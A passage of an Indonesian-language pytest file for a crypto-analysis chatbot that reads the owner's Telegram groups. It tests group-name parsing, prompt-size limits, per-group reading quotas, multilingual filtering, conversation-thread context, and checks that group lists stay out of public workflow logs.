        assert bot.grup_diminta(pesan) == grup, pesan


def test_nama_grup_tidak_menelan_kata_di_belakangnya():
    """"grup cokri di telegram seminggu terakhir" sempat menghasilkan nama grup
    "cokri di telegram seminggu tera" — dipotong di 31 karakter dan tidak akan cocok
    dengan grup mana pun."""
    for pesan, grup in (
            ("apa informasi menarik dari grup cokri di telegram", "cokri"),
            ("info dari grup sui indonesia seminggu terakhir", "sui indonesia"),
            ("ada news apa di grup lighter sebulan ini", "lighter"),
            ("cek grup lighter di tele", "lighter"),
            ("info grup cokri buat hari ini", "cokri")):
        assert bot.grup_diminta(pesan) == grup, (pesan, bot.grup_diminta(pesan))
    # Rentangnya tetap terbaca terpisah, bukan ikut termakan nama grup.
    assert bot.rentang_telegram("info dari grup sui indonesia seminggu terakhir") == 168
    assert bot.rentang_telegram("ada news apa di grup lighter sebulan ini") == 720


def test_niat_riset_memuat_kosakata_yang_wajar():
    """"berita" dan "cek" tidak ada di daftar niat, padahal dua-duanya cara paling wajar
    menanyakannya dalam bahasa Indonesia."""
    for pesan in ("ada berita terbaru apa dari grup lighter?",
                  "cek grup lighter di tele",
                  "ada news apa di telegram",
                  "baca telegram saya dong",
                  "lihat grup cokri dong"):
        assert bot.minta_telegram(pesan), pesan


def test_gerbang_grup_tidak_menangkap_kata_umum():
    """Melonggarkan gerbang ke "nama grup" tidak boleh membuat kalimat biasa memicu
    pembacaan grup PRIBADI user."""
    for pesan in ("ada apa di grup ini", "grup telegram saya isinya apa",
                  "kirim update ke telegram saya", "update webhook telegram",
                  "check telegram bot status", "analisa sol", "halo",
                  "harga eth berapa sekarang"):
        assert not bot.minta_telegram(pesan), pesan


def test_nama_grup_bukan_satuan_waktu_atau_angka():
    """Melonggarkan gerbang ke "nama grup" membuat "rangkum grup 24 jam" terbaca sebagai
    grup bernama "24 jam", dan "ada apa di grup hari ini" sebagai grup bernama "hari".
    Ditangkap penjaga lama, bukan oleh dugaan."""
    for pesan in ("rangkum grup 24 jam", "ada apa di grup hari ini", "grup ini ramai ya",
                  "grup 2024", "ada apa di grup", "rangkum grup terakhir",
                  "grup semua isinya apa"):
        assert bot.grup_diminta(pesan) is None, (pesan, bot.grup_diminta(pesan))
        assert not bot.minta_telegram(pesan), pesan
    # Nama yang diawali angka TAPI punya huruf tetap sah — 0x Protocol itu nyata.
    assert bot.grup_diminta("cek grup 0x Protocol") == "0x Protocol"


def test_harga_btc_dari_grup_benar_benar_terjangkau():
    """minta_harga_btc benar tapi minta_telegram salah = pembaca tidak pernah jalan, dan
    harga dari grup tidak pernah diambil. Fiturnya ada tapi mati — "berapa harga btc di
    telegram" tidak memuat satu pun kata di _TG_NIAT."""
    for pesan in ("berapa harga btc di telegram", "harga btc terbaru dari tele",
                  "btc price now di telegram", "cek harga bitcoin di telegram"):
        assert bot.minta_harga_btc(pesan), pesan
        assert bot.minta_telegram(pesan), pesan
    # Tanpa menyebut telegram, tetap jalur biasa — bukan membuka session.
    for pesan in ("harga btc sekarang", "harga eth berapa", "analisa btc"):
        assert not bot.minta_telegram(pesan), pesan
    # Dan MENGIRIM harga ke telegram tetap bukan permintaan riset.
    assert not bot.minta_telegram("kirim harga btc ke telegram")


def test_acuan_gaya_mentor_benar_benar_masuk_prompt():
    """Pola yang sama dengan bug riset per-grup: acuannya ditulis, dicatat di README,
    punya skrip ujinya sendiri — tapi TIDAK PERNAH dimuat ke prompt mana pun. Bot tidak
    tahu apa-apa kalau user menanyakan gaya mentornya."""
    for pesan in ("gimana sol pakai gaya mentor saya", "ini setup kalimasada bukan?",
                  "ada order block di btc?", "ema 13/21 sol gimana",
                  "sol udah tembus range belum", "zona demand eth di mana"):
        assert "Kalimasada" in bot.build_chat_prompt(pesan), pesan
    for pesan in ("analisa sol", "halo", "menurutmu btc gimana", "harga eth berapa"):
        assert "Kalimasada" not in bot.build_chat_prompt(pesan), pesan
    # Vonis pengukurannya ikut, bukan cuma kerangkanya — kalau tidak, bot akan
    # menyajikannya seolah metode teruji.
    p = bot.build_chat_prompt("ini setup kalimasada bukan?")
    assert "lebih buruk daripada masuk di" in p and "di dalam derau" in p
    assert "JANGAN" in p and "teruji" in p


def test_gagal_aman_dipersempit_penanda_topik():
    """"purnama bearish?" dan "industri ai lagi bearish" lolos pesan_pasar lewat kata
    "bearish", tidak punya aset maupun rumpun, lalu memuat SELURUH blok — 64-65 rb
    karakter. Padahal topiknya terbaca jelas."""
    for pesan, tanda in (("purnama bearish?", "hasilnya NULL"),
                         ("industri ai lagi bearish", "AI")):
        p = bot.build_chat_prompt(pesan)
        assert len(p) < 45000, (pesan, len(p))
        assert tanda in p, pesan
    # Dan blok yang tidak nyambung TIDAK ikut terseret.
    assert "Kalimasada" not in bot.build_chat_prompt("purnama bearish?")
    assert "Riset grup Telegram" not in bot.build_chat_prompt("purnama bearish?")
    # Yang sudah benar sebelumnya tidak berubah.
    # Ambangnya longgar: yang dijaga adalah TIDAK meledak jadi 60 rb, bukan angka persis.
    assert len(bot.build_chat_prompt("analisa sol")) < 40000
    assert len(bot.build_chat_prompt("halo")) < 18000


def test_setiap_acuan_di_data_bisa_dicapai():
    """Penjaga atas pola yang sudah muncul DUA KALI sesi ini: berkas acuan ditulis
    lengkap dengan tesnya, tapi tidak pernah dimuat ke prompt mana pun sehingga botnya
    tidak pernah tahu isinya."""
    import glob
    prompt = "".join(open(p, encoding="utf-8").read()
                     for p in glob.glob(os.path.join(AKAR, "cloud", "prompts", "*.md")))
    kode = "".join(open(p, encoding="utf-8").read()
                   for p in glob.glob(os.path.join(AKAR, "cloud", "*.py")))
    for jalur in glob.glob(os.path.join(AKAR, "cloud", "data", "*.md")):
        nama = os.path.basename(jalur)
        assert nama in prompt or f'"data", "{nama}"' in kode or nama in kode, \
            f"{nama} tidak pernah sampai ke prompt maupun kode — acuan yang tak terpakai"


def test_daftar_grup_tidak_pernah_masuk_log_publik():
    """Repo ini PUBLIK, jadi log Actions-nya juga publik. Mencetak daftar grup ke sana
    sama saja menerbitkan komunitas, minat, dan kemungkinan tempat kerja pemiliknya —
    alasan yang sama kenapa TELEGRAM_GRUP disimpan sebagai secret sejak awal."""
    p = os.path.join(AKAR, ".github", "workflows", "daftar-grup.yml")
    assert os.path.exists(p), "workflow daftar grup belum ada"
    s = open(p, encoding="utf-8").read()
    assert "> daftar.json" in s, "keluaran wajib dialihkan ke berkas"
    for bocor in ("cat daftar.json", "echo \"$(cat daftar", "python cloud/tgbaca.py --daftar-json\n"):
        assert bocor not in s, bocor
    # Dikirim ke Telegram, dan berkas sementaranya dibersihkan.
    assert "api.telegram.org" in s and "rm -f daftar.json" in s
    # Manual saja — bukan terjadwal, bukan otomatis.
    assert "workflow_dispatch" in s and "schedule" not in s
    # Memegang session TAPI tidak menjalankan model, sama seperti step pembaca.
    assert "TELEGRAM_SESSION" in s and "claude" not in s.lower()


def test_daftar_json_menyusun_kategori_dari_nama():
    """Menyusun TELEGRAM_GRUP dengan tangan berarti mengetik ulang nama penuh emoji dan
    bendera; satu huruf meleset membuat grupnya diam-diam tidak pernah terbaca."""
    assert _tg._tebak_kategori("cryptojoblist") == "kerja"
    assert _tg._tebak_kategori("Genjot Candlestick (khusus forex)") == "forex"
    assert _tg._tebak_kategori("arofx academy") == "forex"
    assert _tg._tebak_kategori("Bitget Announcements") == "crypto"
    assert _tg._tebak_kategori("") == "crypto"
    src = open(os.path.join(AKAR, "cloud", "tgbaca.py"), encoding="utf-8").read()
    assert "--daftar-json" in src


def test_dm_tidak_pernah_terbaca_termasuk_percakapan_layanan():
    """User menambahkan satu PERCAKAPAN dengan Bitget. Kalau itu DM, ia tidak akan pernah
    terbaca — dan itu batas yang disengaja, bukan kelalaian: isi DM adalah percakapan
    dengan pihak yang tidak pernah setuju dianalisa mesin."""
    dm = type("D", (), {"name": "Bitget", "is_group": False, "is_channel": False})()
    kanal = type("D", (), {"name": "Bitget Announcements", "is_group": False,
                           "is_channel": True})()
    assert not _tg._grup_saja(dm)
    assert _tg._grup_saja(kanal)
    # Dan daftar grup pun tidak memuat DM.
    class _K:
        def iter_dialogs(self):
            return iter([dm, kanal])
    assert _tg.nama_grup(_K()) == ["Bitget Announcements"]


def test_pesan_bahasa_lain_tidak_dibuang_saringan():
    """Anggota grup memakai bahasa berbeda-beda. Aksara CJK memuat 2-3 kali informasi per
    karakter dibanding Latin — pengumuman utuh berbahasa Mandarin sering hanya 27 karakter,
    dan ambang 45 membuangnya. Diukur: 3 dari 11 contoh multibahasa dibuang, semuanya CJK."""
    berisi = [
        "Aave announces partnership with BNY for tokenized bond settlement today",
        "Unlock ASTER 15 persen dijadwalkan 12 September 2026 menurut dokumen resmi",
        "Aave 宣布与纽约梅隆银行合作，推出代币化债券结算服务",
        "ASTER 将于 9 月 12 日解锁 15% 供应量",
        "AaveがBNYと提携し、トークン化された債券の決済を開始",
        "에이브가 BNY와 제휴하여 토큰화된 채권 결제를 시작한다고",
        "Aave объявила о партнёрстве с BNY для расчётов по облигациям",
    ]
    for teks in berisi:
        assert _tg._layak(teks), teks[:40]
    # Tapi sapaan & reaksi CJK tetap dibuang — ambangnya diturunkan, bukan dimatikan.
    for teks in ("早上好", "哈哈哈哈", "gm all"):
        assert not _tg._layak(teks), teks
    src = open(os.path.join(AKAR, "cloud", "tgbaca.py"), encoding="utf-8").read()
    assert "PANJANG_MINIMUM_CJK" in src
    # Rantainya juga harus DIBERI TAHU, bukan cuma saringannya yang dilonggarkan.
    assert "BAHASA:" in src and "melewatkan pesan hanya karena bahasanya" in src
    seed = open(os.path.join(AKAR, "cloud", "prompts", "peran", "pemulung.md"),
                encoding="utf-8").read()
    assert "Bahasa apa pun ikut dipungut" in seed
    assert "TIDAK YAKIN TERJEMAHANNYA" in seed, "menebak terjemahan lebih buruk dari mengaku"


def test_satu_grup_diminta_dibaca_sedalam_mungkin():
    """Batas 40-80 pesan per grup ada untuk MEMBAGI jatah ke banyak grup. Ketika user
    meminta SATU grup, batas itu justru memotong isi yang ia minta dibaca seluruhnya."""
    for jam in (24, 168, 720):
        biasa = _tg.jatah(jam)
        fokus = _tg.jatah(jam, fokus=True)
        assert fokus[1] == fokus[0], "seluruh jatah untuk grup itu"
        assert fokus[1] > biasa[1] * 5, (jam, biasa, fokus)
        assert fokus[2] > biasa[2] and fokus[3] > biasa[3]
    # Plafonnya tetap ada — "semua percakapan" di grup ramai bisa ribuan pesan.
    assert _tg.jatah(720, fokus=True)[0] <= 1000
    src = open(os.path.join(AKAR, "cloud", "tgbaca.py"), encoding="utf-8").read()
    assert "fokus=bool(a.grup_sebut) and len(saring or []) == 1" in src, \
        "fokus hanya saat TEPAT satu grup yang diminta"


def test_potongan_nama_yang_tidak_cocok_dilaporkan():
    """Potongan nama di TELEGRAM_GRUP yang tidak cocok satu grup pun hampir pasti salah
    ketik — dan sekarang gagal DIAM-DIAM. Diukur pada enam nama yang ditulis user:
    tiga di antaranya tidak cocok karena ejaan ("comunity", "announsements")."""
    from datetime import datetime as _dt, timezone as _tz
    monkey = _tg._peta_topik
    _tg._peta_topik = lambda k, e: {}
    try:
        d = _Dialog("Alpha Community", [_Pesan("kabar yang cukup panjang untuk lolos", 5)])
        jejak = {}
        _tg.kumpulkan(jam=24, saring_nama=["Alpha", "Salah Ketik"], k=_Klien([d]),
                      jejak=jejak)
        assert jejak["saring_nihil"] == ["Salah Ketik"], jejak["saring_nihil"]
        jejak2 = {}
        _tg.kumpulkan(jam=24, saring_nama=["Alpha"], k=_Klien([d]), jejak=jejak2)
        assert jejak2["saring_nihil"] == []
    finally:
        _tg._peta_topik = monkey
    src = open(os.path.join(AKAR, "cloud", "tgbaca.py"), encoding="utf-8").read()
    assert "ADA NAMA DI DAFTAR YANG TIDAK COCOK" in src
    assert "Hampir pasti salah ketik" in src


def test_action_github_tidak_memakai_runtime_usang():
    """GitHub menghentikan Node 20 di runner; action yang menargetkannya dipaksa jalan di
    Node 24 dengan peringatan, dan pada akhirnya berhenti didukung. Peringatan itu muncul
    di SETIAP run, jadi ia juga melatih mata untuk mengabaikan peringatan.

    Ambang di bawah adalah mayor PERTAMA yang menargetkan Node 24 — diperiksa langsung ke
    rilis masing-masing action, bukan ditebak."""
    import glob
    import re as _re
    minimum = {"actions/checkout": 5, "actions/setup-python": 6,
               "actions/setup-node": 5, "actions/upload-artifact": 5}
    usang = []
    for p in glob.glob(os.path.join(AKAR, ".github", "workflows", "*.yml")):
        for aksi, ver in _re.findall(r"uses:\s+(actions/[\w-]+)@v(\d+)",
                                     open(p, encoding="utf-8").read()):
            if aksi in minimum and int(ver) < minimum[aksi]:
                usang.append((os.path.basename(p), f"{aksi}@v{ver}"))
    assert not usang, f"action bernode usang: {usang}"


def test_semua_workflow_ter_parse():
    """Berkas workflow yang rusak membuat GitHub menolak SELURUHNYA — runnya gagal tanpa
    satu job pun dibuat, tanpa log, dan botnya mati empat hari tanpa ada yang tahu.
    Sudah terjadi sekali; penjaganya tidak boleh cuma ingatan."""
    import glob
    yaml = pytest.importorskip("yaml")
    for p in glob.glob(os.path.join(AKAR, ".github", "workflows", "*.yml")):
        d = yaml.safe_load(open(p, encoding="utf-8"))
        assert d and d.get("jobs"), os.path.basename(p)


def test_daftar_json_membuang_nama_kembar():
    """Dua dialog bisa bernama SAMA — grup dan kanal terpisah dengan judul identik.
    Tanpa dedup namanya muncul dua kali di JSON, dan user menempelkan potongan kembar
    yang mubazir. Terlihat pada keluaran produksi pertama."""
    import json as _json
    import io as _io
    class _D:
        def __init__(self, n):
            self.name, self.is_group, self.is_channel = n, True, False
    class _K:
        def iter_dialogs(self):
            return iter([_D("Alpha Wallet"), _D("Alpha Wallet"), _D("Beta Jobs")])
        def __enter__(self):
            return self
        def __exit__(self, *a):
            return False
    asli = _tg.klien
    _tg.klien = lambda: _K()
    keluar = _io.StringIO()
    simpan = sys.stdout
    sys.stdout = keluar
    try:
        _tg.daftar_json()
    finally:
        sys.stdout = simpan
        _tg.klien = asli
    d = _json.loads(keluar.getvalue())
    semua = [x for v in d.values() for x in v]
    assert len(semua) == len(set(semua)), semua
    assert semua.count("Alpha Wallet") == 1


def test_jatah_dibagi_rata_ke_semua_grup():
    """Bug skala, ditemukan sapuan keenam: dengan 30 grup dan jendela 60 hari, jatah TOTAL
    dihabiskan grup-grup PERTAMA dalam urutan iter_dialogs — hanya 6 dari 30 yang terbaca,
    24 tidak tersentuh sama sekali. Dan yang menang selalu grup yang sama, jadi sebagian
    grup tidak akan pernah terbaca sekali pun."""
    import random as _r
    from datetime import datetime as _dt, timedelta as _td, timezone as _tz
    monkey = _tg._peta_topik
    _tg._peta_topik = lambda k, e: {}
    _r.seed(7)
    try:
        grup = []
        for i in range(30):
            # Isi WAJIB unik per grup: dedup lintas-grup memang membuang yang kembar,
            # dan fixture yang identik akan terlihat seperti jatah yang tidak terbagi.
            pesan = [_Pesan(f"Grup {i:02d} pesan {j:03d}: unlock ASTER dijadwalkan "
                            f"September 2026 menurut dokumen resmi tim",
                            _r.randint(1, 60 * 24 * 55)) for j in range(120)]
            pesan.sort(key=lambda x: x.date, reverse=True)
            grup.append(_Dialog(f"Grup Nomor {i:02d}", pesan))
        jejak = {}
        hasil = _tg.kumpulkan(jam=1440, k=_Klien(grup), jejak=jejak)
        assert len({x[0] for x in hasil}) == 30, len({x[0] for x in hasil})
        assert jejak["grup_cocok"] == 30 and jejak["grup_terbaca"] == 30
    finally:
        _tg._peta_topik = monkey


def test_grup_tak_terbaca_dilaporkan_dengan_angka():
    """"jumlahnya tidak diketahui" adalah jawaban yang benar dulu — sebelum grup yang
    cocok didaftarkan lebih dulu. Sekarang angkanya diketahui, jadi menyebut "tidak
    diketahui" berarti menahan informasi yang ada."""
    k = _tg._kalimat_lewat({"lewat": {"A": (5, False)}, "jatah_habis": True,
                            "grup_cocok": 30, "grup_terbaca": 6})
    assert "24 dari 30 grup tidak sempat dibaca" in k, k
    penuh = _tg._kalimat_lewat({"lewat": {"A": (5, False)}, "jatah_habis": True,
                                "grup_cocok": 30, "grup_terbaca": 30})
    assert "semua grup sempat kebagian" in penuh
    assert "tidak diketahui" not in k and "tidak diketahui" not in penuh


def test_fokus_satu_grup_tidak_ikut_dibagi():
    """Pembagian rata itu untuk sapuan banyak grup. Saat SATU grup diminta, membaginya
    justru mengembalikan pemotongan yang baru saja dihapus."""
    src = open(os.path.join(AKAR, "cloud", "tgbaca.py"), encoding="utf-8").read()
    assert "if cocok and not fokus:" in src
    assert "maks_total // len(cocok)" in src


@pytest.mark.parametrize("pesan", [
    "cari penyebab kenapa lit naik hari ini", "kenapa lit naik", "lit naik kenapa ya",
    "penyebab hype anjlok apa", "hype anjlok kenapa", "why did aster pump today",
    "aster pump why", "apa yang bikin ondo melonjak", "ondo turun karena apa ya",
])
def test_pertanyaan_sebab_pasar_tidak_bergantung_daftar_ticker(pesan):
    """Bug produksi 3 Sep: "cari penyebab kenapa lit naik hari ini" dinilai RINGAN
    (8 putaran) karena LIT tidak ada di daftar 55 ticker, lalu MATI dengan "Reached max
    turns" — user menerima galat, bukan jawaban. Koin yang ditanyakan justru sering yang
    belum terdaftar."""
    assert bot.pesan_pasar(pesan), pesan
    assert bot.bobot_chat(pesan, False)[2] >= 20, pesan


@pytest.mark.parametrize("pesan", [
    "kenapa kamu bilang tunggu?", "halo", "makasih ya", "apa itu RAG?",
    "kok beda dengan yang tadi?",
])
def test_sebab_tanpa_arah_tidak_naik_kelas(pesan):
    """Polanya menuntut KEDUANYA: kata sebab DAN kata arah. "kenapa kamu bilang tunggu"
    tidak punya arah, jadi ia tetap ringan."""
    assert bot.bobot_chat(pesan, False)[2] == 8, pesan


def test_kehabisan_putaran_mengirim_jawaban_sebagian():
    """Claude keluar exit 1 dengan "Reached max turns", tapi stdout sering sudah berisi
    jawaban yang hampir jadi. Membuangnya berarti user tidak menerima apa pun — padahal
    seluruh pekerjaan dan tokennya sudah dibayar."""
    import shutil as _sh
    import subprocess as _sp
    which_asli, run_asli = _sh.which, _sp.run
    _sh.which = lambda x: "/usr/bin/claude"

    class _R:
        def __init__(self, rc, out, err):
            self.returncode, self.stdout, self.stderr = rc, out, err

    try:
        # Ada jawaban -> dikirim, dengan penanda terpotong.
        _sp.run = lambda cmd, **k: _R(1, "LIT naik 34% hari ini. " * 20,
                                      "Error: Reached max turns (8)")
        out, err = bot.run_claude("x", 10, 8)
        assert err is None and out and "terpotong" in out
        assert "batas 8 langkah" in out
        # Tidak ada jawaban -> tetap galat, jangan mengirim potongan kosong.
        _sp.run = lambda cmd, **k: _R(1, "", "Error: Reached max turns (8)")
        assert bot.run_claude("x", 10, 8)[0] is None
        # Terlalu pendek untuk berguna -> juga galat.
        _sp.run = lambda cmd, **k: _R(1, "hm", "Error: Reached max turns (8)")
        assert bot.run_claude("x", 10, 8)[0] is None
        # Galat LAIN tetap galat — jangan mengirim stdout mentah sebagai jawaban.
        _sp.run = lambda cmd, **k: _R(1, "x" * 500, "Error: authentication failed")
        assert bot.run_claude("x", 10, 8)[0] is None
    finally:
        _sh.which, _sp.run = which_asli, run_asli


def test_notasi_timeframe_h4_bukan_4h():
    """Diminta user: jam ditulis H1/H4, harian/mingguan dieja penuh. Kunci DATA di brief
    tetap `1d`/`4h`/`1w` — itu nama field yang dipakai memanggil API bursa, dan mengubahnya
    akan memutus pengambilan data."""
    for pesan in ("analisa sol", "menurutmu btc gimana", "kenapa lit naik"):
        p = bot.build_chat_prompt(pesan)
        assert "NOTASI TIMEFRAME" in p, pesan
        assert "H1 / H4" in p and "daily" in p and "weekly" in p
    # Sapaan tidak pernah menyebut timeframe — aturannya tidak boleh dibayar di situ.
    assert "NOTASI TIMEFRAME" not in bot.build_chat_prompt("halo")
    assert len(bot.build_chat_prompt("halo")) < 18000

    import glob
    for jalur in glob.glob(os.path.join(AKAR, "cloud", "prompts", "*.md")):
        isi = open(jalur, encoding="utf-8").read()
        # Baris ATURAN-nya sendiri memuat "4H" sebagai contoh yang DILARANG; abaikan.
        for baris in isi.split("\n"):
            if "NOTASI TIMEFRAME" in baris or "bukan 1H" in baris:
                continue
            assert "weekly/1D/4H" not in baris and "weekly/1d/4h" not in baris, jalur
    # Kunci internal HARUS utuh, kalau tidak pengambilan candle putus.
    ind = open(os.path.join(AKAR, "cloud", "indicators.py"), encoding="utf-8").read()
    assert '"1d": "1d", "4h": "4h"' in ind
    assert '"1d": 1440, "4h": 240' in ind


def test_pertanyaan_sebab_tanpa_aset_tidak_memuat_seluruh_blok():
    """Menaikkan "kenapa X naik" ke tingkat pasar membuatnya lolos pesan_pasar, dan tanpa
    aset yang dikenali ia langsung jatuh ke gagal-aman: 59.337 karakter untuk satu
    kalimat. Regresi yang lahir dari perbaikan sebelumnya di commit yang sama."""
    assert len(bot.build_chat_prompt("kenapa lit naik")) < 40000
    # Penanda topik harus MENANG atas jaring crypto — "kenapa nvda turun" itu saham.
    p = bot.build_chat_prompt("kenapa nvda turun")
    assert len(p) < 40000
    assert "saham-forex" not in p          # penanda blok tidak boleh bocor
    assert "Pertanyaan SAHAM" in p, "rumpun saham harus menang atas jaring crypto"
    # Emas tetap ke rumpun forex/gold.
    assert "gold_drivers" in bot.build_chat_prompt("kenapa emas naik")


def _pasang_utas(alur, jeda=300):
    """Pasang riwayat percakapan tiruan. Return fungsi pemulih."""
    import time as _t
    chat = "1"
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: [
        {"chat": bot._id_chat(chat), "waktu": _t.time() - (len(alur) - i) * jeda,
         "waktu_utc": "x", "pesan": p, "balasan": b, "angka_kunci": []}
        for i, (p, b) in enumerate(alur)]
    return chat, (lambda: setattr(bot, "_muat_riwayat", asli))


_ALUR = [("analisa sol", "SOL 214, EMA21 240. TUNGGU DULU."),
         ("kenapa tunggu?", "Karena harga di bawah EMA21 dan funding positif."),
         ("kalau tembus 240 gimana?", "Kalau close harian di atas 240, biasnya berubah."),
         ("volumenya gimana?", "Volume 24 jam turun 18 persen."),
         ("berarti lemah ya?", "Ya, penurunan volume saat rebound biasanya rapuh."),
         ("target realistisnya?", "Resistensi terdekat 232, lalu 248."),
         ("stop di mana?", "Di bawah swing low 198."),
         ("oke, risk rewardnya?", "Dari 214 ke 232 dengan stop 198: sekitar 1,1."),
         ("btc gimana?", "BTC 78k, konsolidasi."),
         ("makasih", "Sama-sama.")]


def test_diskusi_panjang_tetap_tersambung():
    """Batas 3 giliran memotong diskusi nyata di tempat yang salah: setelah sepuluh
    giliran membahas SOL, "kalau sol turun ke 198 gimana" hanya membawa tiga giliran
    TERAKHIR — yang kebetulan berisi selipan "btc gimana" dan "makasih", sementara seluruh
    benang SOL-nya hilang."""
    chat, pulih = _pasang_utas(_ALUR)
    try:
        k = bot.konteks_percakapan(chat, pesan="kalau sol turun ke 198 gimana")
        assert k.count("] User:") >= 6, k.count("] User:")
        for harus in ("stop di mana?", "target realistisnya?", "volumenya gimana?"):
            assert harus in k, harus
    finally:
        pulih()


def test_ganti_topik_memutus_benang_lama():
    """"kecuali yang dibicarakan sudah beda konteks" — pindah ke BTC setelah sepuluh
    giliran SOL tidak boleh menyeret seluruh diskusi SOL-nya."""
    chat, pulih = _pasang_utas(_ALUR)
    try:
        k = bot.konteks_percakapan(chat, pesan="btc gimana")
        assert "analisa sol" not in k and "stop di mana?" not in k, k[:400]
        assert "btc gimana?" in k
        assert k.count("] User:") <= 3
    finally:
        pulih()


def test_lanjutan_tanpa_penanda_selalu_dapat_giliran_terakhir():
    """Lanjutan sependek "kenapa?" tidak punya penanda apa pun, dan tidak bisa dipahami
    tanpa giliran sebelumnya. Dua terakhir selalu ikut apa pun utasnya."""
    chat, pulih = _pasang_utas(_ALUR)
    try:
        for pesan in ("kenapa?", "jadi kesimpulannya apa", "maksudnya gimana"):
            k = bot.konteks_percakapan(chat, pesan=pesan)
            assert k.count("] User:") >= 2, pesan
            assert "makasih" in k, pesan
    finally:
        pulih()


def test_utas_tidak_membengkakkan_sapaan():
    """Riwayat panjang tidak boleh membuat prompt sapaan melewati penjaganya."""
    chat, pulih = _pasang_utas(_ALUR)
    try:
        assert bot.RIWAYAT_MAKS_UTAS >= 6
        k = bot.konteks_percakapan(chat, pesan="kalau sol turun ke 198 gimana")
        assert len(k) < 3000, len(k)     # utas terpanjang pun tetap murah
        assert len(bot.build_chat_prompt("halo")) < 18000
    finally:
        pulih()


def test_utas_bertahan_walau_pembukanya_sudah_lewat_jendela():
    """Ditemukan sapuan ketujuh. Kalau giliran PEMBUKA utas ("analisa sol") sudah keluar
    dari jendela 6 jam, sisa utasnya tidak punya penanda apa pun — dan seluruh diskusi
    panjang runtuh jadi dua giliran justru saat paling dibutuhkan."""
    import time as _t
    chat = "1"
    asli = bot._muat_riwayat
    lama = [("analisa sol kemarin", "SOL 190 waktu itu."), ("targetnya berapa", "220.")]
    segar = [(f"pertanyaan segar {i}", f"jawaban {i}") for i in range(8)]
    bot._muat_riwayat = lambda: (
        [{"chat": bot._id_chat(chat), "waktu": _t.time() - 30 * 3600 + i, "waktu_utc": "x",
          "pesan": p, "balasan": b, "angka_kunci": []} for i, (p, b) in enumerate(lama)]
        + [{"chat": bot._id_chat(chat), "waktu": _t.time() - (8 - i) * 300,
            "waktu_utc": "x", "pesan": p, "balasan": b, "angka_kunci": []}
           for i, (p, b) in enumerate(segar)])
    try:
        k = bot.konteks_percakapan(chat, pesan="kalau sol turun gimana")
        assert k.count("] User:") >= 6, k.count("] User:")
    finally:
        bot._muat_riwayat = asli


def test_utas_tanpa_penanda_tidak_membatalkan_pemutusan_topik():
    """Melonggarkan ke "giliran tanpa penanda ikut" tidak boleh membuat pindah topik
    berhenti memutus — dua sifat itu harus berlaku bersamaan."""
    chat, pulih = _pasang_utas(_ALUR)
    try:
        k = bot.konteks_percakapan(chat, pesan="btc gimana")
        assert "analisa sol" not in k and "stop di mana?" not in k
        assert k.count("] User:") <= 3
    finally:
        pulih()


def test_utas_tahan_riwayat_acak():
    """Uji properti: 200 riwayat acak (0-40 giliran, sebagian objek kembar) tidak boleh
    membuat _utas melempar, melebihi batas, atau mengembalikan konteks raksasa."""
    import random as _r
    import time as _t
    chat = "1"
    asli = bot._muat_riwayat
    _r.seed(11)
    kata = ["analisa sol", "btc gimana", "kenapa tunggu", "emas naik", "makasih",
            "", "   ", "?", "fomc gimana"]
    try:
        for _ in range(200):
            n = _r.choice([0, 1, 2, 3, 8, 21, 40])
            bot._muat_riwayat = lambda n=n: [
                {"chat": bot._id_chat(chat), "waktu": _t.time() - (n - i) * 120,
                 "waktu_utc": "x", "pesan": _r.choice(kata), "balasan": _r.choice(kata),
                 "angka_kunci": []} for i in range(n)]
            k = bot.konteks_percakapan(chat, pesan=_r.choice(kata + [None]))
            assert k.count("] User:") <= bot.RIWAYAT_MAKS_UTAS
            assert len(k) < 20000
    finally:
        bot._muat_riwayat = asli


def test_pesan_produksi_nyata_tidak_ada_yang_meledak():
    """Sapuan kedelapan memakai 35 pesan SUNGGUHAN yang dipanen dari log Actions, bukan
    contoh buatan. Lima di antaranya memuat 53-65 rb karakter — semuanya pertanyaan crypto
    yang asetnya tidak ada di daftar 55 ticker."""
    nyata = [
        "bagaimana performa aster untuk seminggu kedepan",
        "kalo buy di 0.002551 bagaimana menurutmu?",
        "apabila dilihat di timeframe weekly, masih possible turun sampai 55k-58k",
        "hasil analisa pribadi saya begini",
        "tapi kenapa harga btc stagnan?",
        "cari informasi mengenai eden, soalnya mentor saya buy spot eden",
        "berikan alasan btc akan bull dan btc akan bear lalu padukan",
        "bagaimana pandanganmu terhadap btc untuk seminggu kedepan?",
    ]
    for pesan in nyata:
        n = len(bot.build_chat_prompt(pesan))
        assert n < 45000, (pesan, n)
    # Pertanyaan emas & saham TIDAK boleh kehilangan rumpunnya karena tebakan crypto.
    assert "gold_drivers" in bot.build_chat_prompt(
        "menurut saya gold akan naik ketika data actualnya rilis")
    assert "Pertanyaan SAHAM" in bot.build_chat_prompt("analisa saham nvda")


def test_permintaan_temuan_tanpa_aset_dapat_putaran_cukup():
    """Dua pesan produksi nyata: "ada informasi baru dan menarik apa selama 7 hari
    terakhir" dan "kalo secara fundamental di X apakah ada informasi yang menarik".
    Tidak menyebut aset apa pun, jadi seluruh saringan melewatkannya — lalu menjalankan
    riset web dengan 8 putaran dan terpotong di tengah."""
    for pesan in ("ada informasi baru dan menarik apa selama 7 hari terakhir",
                  "kalo secara fundamental di X apakah ada informasi yang menarik"):
        detik, _m, putaran, label = bot.bobot_chat(pesan, False)
        assert putaran >= 20, (pesan, putaran)
        assert "temuan" in label
    # Sapaan dan lanjutan pendek TIDAK ikut naik — obrolan_murni menyaringnya.
    for pesan in ("halo", "makasih ya", "kok beda dengan yang tadi?", "maksudnya gimana",
                  "bagaimana menurutmu?", "apa itu RAG?"):
        assert bot.bobot_chat(pesan, False)[2] == 8, pesan


# ------------------------- evaluasi diri: kesimpulan lama diperiksa ke angka baru

def _pasang_kunci(balasan, jam=1):
    import time as _t
    chat = "1"
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: [{
        "chat": bot._id_chat(chat), "waktu": _t.time() - jam * 3600, "waktu_utc": "x",
        "pesan": "analisa sol", "balasan": balasan,
        "angka_kunci": bot.angka_kunci(balasan)}]
    return chat, (lambda: setattr(bot, "_muat_riwayat", asli))


_BAL = "SOL $214,50. RSI 62. Invalidasi di bawah $198. Kesimpulan: TUNGGU DULU."


def test_level_invalidasi_tertembus_dilaporkan():
    """Model yang membaca riwayat cenderung mengulang kesimpulan lamanya UTUH — bentuk
    kesalahan yang paling sulit dilihat, karena jawabannya terdengar konsisten justru saat
    sudah tidak berlaku. Yang paling tajam: level invalidasi yang ia tetapkan SENDIRI
    ternyata sudah tertembus."""
    chat, pulih = _pasang_kunci(_BAL)
